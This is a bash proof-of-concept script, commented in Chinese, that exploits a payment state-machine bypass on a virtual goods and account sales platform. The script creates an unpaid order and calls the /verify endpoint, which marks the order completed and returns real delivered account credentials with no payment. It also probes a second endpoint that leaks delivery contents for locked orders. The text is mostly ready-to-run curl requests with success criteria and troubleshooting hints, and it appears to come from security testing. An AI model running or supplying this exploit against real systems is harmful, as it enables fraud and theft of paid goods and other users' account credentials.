#!/usr/bin/env bash
# =============================================================================
# 虚拟商品/账号销售平台：POST /api/orders/{id}/verify 零支付翻转订单为 completed/unlocked
# 并在同一响应内下发真实交付凭据（支付状态机绕过）
# =============================================================================
# 前置条件
#   1) 一个自注册普通 customer 账号的 HS256 JWT（Authorization: Bearer <JWT>）
#   2) 一个 delivery_type=automatic 且有库存的商品变体：
#      product_id / variant_id / parameter_id / option_id（商品详情接口或前端取）
#   3) 只操作本人订单；他人 token 打同一单应 403（归属校验在位，本条不是 IDOR）
#
# 判据（四条同时成立）
#   a) 建单：status=pending / payment_id=null / unlocked=false，且 amount>0
#   b) GET /api/orders/{id}：同单 delivered_content=null、delivered_at=null（正路径有支付门禁）
#   c) POST /api/orders/{id}/verify：200 "Order verified successfully"，同一响应里
#      status=completed、unlocked=true、delivered_content 非空（真实账号口令）；
#      同时 payment_id 仍 null、payment_attempts_count=0、
#      delivered_at/completed_at/account_id/deliveries 全为 null ⇒ 纯状态位翻转，支付与发货记账被绕过
#   d) 重复 POST 仍 200 且凭据不变（幂等，可反复取用）
#
# 第二个暴露面（独立于 verify）：GET /api/orders/my-orders 对 unlocked=false 的订单也直出 delivered_content
#
# 常见失败原因
#   * 401 {"error":"Access denied. No token provided."}  -> 漏了 Authorization 头
#   * 403 {"error":"Access denied"}                      -> 用了他人 token / 订单不属于该 user_id
#   * 200 但 delivered_content=null                      -> 商品非 automatic 或账号池已空，换有库存变体
#   * 404                                                -> 订单 id 不存在或路由未启用
#   * POST /api/orders/{id}/confirm 返回 400 不代表 verify 也不通（confirm 侧另有交付前置门禁）
# =============================================================================
set -u
BASE="${BASE:-https://<target>}"
JWT="${JWT:?export JWT=<本人 customer JWT>}"
PRODUCT_ID="${PRODUCT_ID:-13}"; VARIANT_ID="${VARIANT_ID:-10}"    # 示例值，按目标实际变体改
PARAM_ID="${PARAM_ID:-12}";     OPTION_ID="${OPTION_ID:-37}"

echo "== [1] 零支付建单（基线） =="
CREATE=$(curl -sk -X POST "$BASE/api/orders" \
  -H "Authorization: Bearer $JWT" -H 'Content-Type: application/json' -H "Origin: $BASE" \
  --data "{\"product_id\":${PRODUCT_ID},\"variant_id\":${VARIANT_ID},\"quantity\":1,\"parameter_options\":[{\"parameter_id\":${PARAM_ID},\"option_id\":${OPTION_ID}}]}")
echo "$CREATE"
OID=$(printf '%s' "$CREATE" | python3 -c 'import sys,json;print(json.load(sys.stdin)["order"]["id"])')

echo "== [2] 正路径对照：GET /api/orders/$OID 应 delivered_content=null =="
curl -sk "$BASE/api/orders/$OID" -H "Authorization: Bearer $JWT" \
  | python3 -c 'import sys,json;o=json.load(sys.stdin)["order"];print({k:o.get(k) for k in ("id","status","payment_id","unlocked","delivered_at","delivered_content")})'

echo "== [3] 主判据：零支付 verify =="
curl -sk -X POST "$BASE/api/orders/$OID/verify" \
  -H "Authorization: Bearer $JWT" -H 'Content-Type: application/json' -H "Origin: $BASE" \
  --data '{}' \
  | python3 -c 'import sys,json;r=json.load(sys.stdin);o=r["order"];print(r.get("message"));print({k:o.get(k) for k in ("status","payment_id","unlocked","delivered_at","completed_at","account_id","deliveries","payment_attempts_count")});print("delivered_len=",len(o.get("delivered_content") or []))'

echo "== [4] 幂等复取 =="
curl -sk -X POST "$BASE/api/orders/$OID/verify" -H "Authorization: Bearer $JWT" \
  -H 'Content-Type: application/json' -H "Origin: $BASE" --data '{}' | head -c 400; echo

echo "== [5] 第二暴露面：/api/orders/my-orders 对未解锁订单直出交付原文 =="
curl -sk "$BASE/api/orders/my-orders" -H "Authorization: Bearer $JWT" \
  | python3 -c 'import sys,json;d=json.load(sys.stdin);print("count=",d.get("count"));[print(o["id"],o.get("status"),o.get("unlocked"),"delivered_len=",0 if o.get("delivered_content") is None else len(o["delivered_content"])) for o in d.get("orders",[])]'

echo "== [6] 归属对照（可选）：换他人 JWT 打同一单应 403 =="
# curl -sk -o /dev/null -w '%{http_code}\n' -X POST "$BASE/api/orders/$OID/verify" \
#   -H "Authorization: Bearer $OTHER_JWT" -H 'Content-Type: application/json' --data '{}'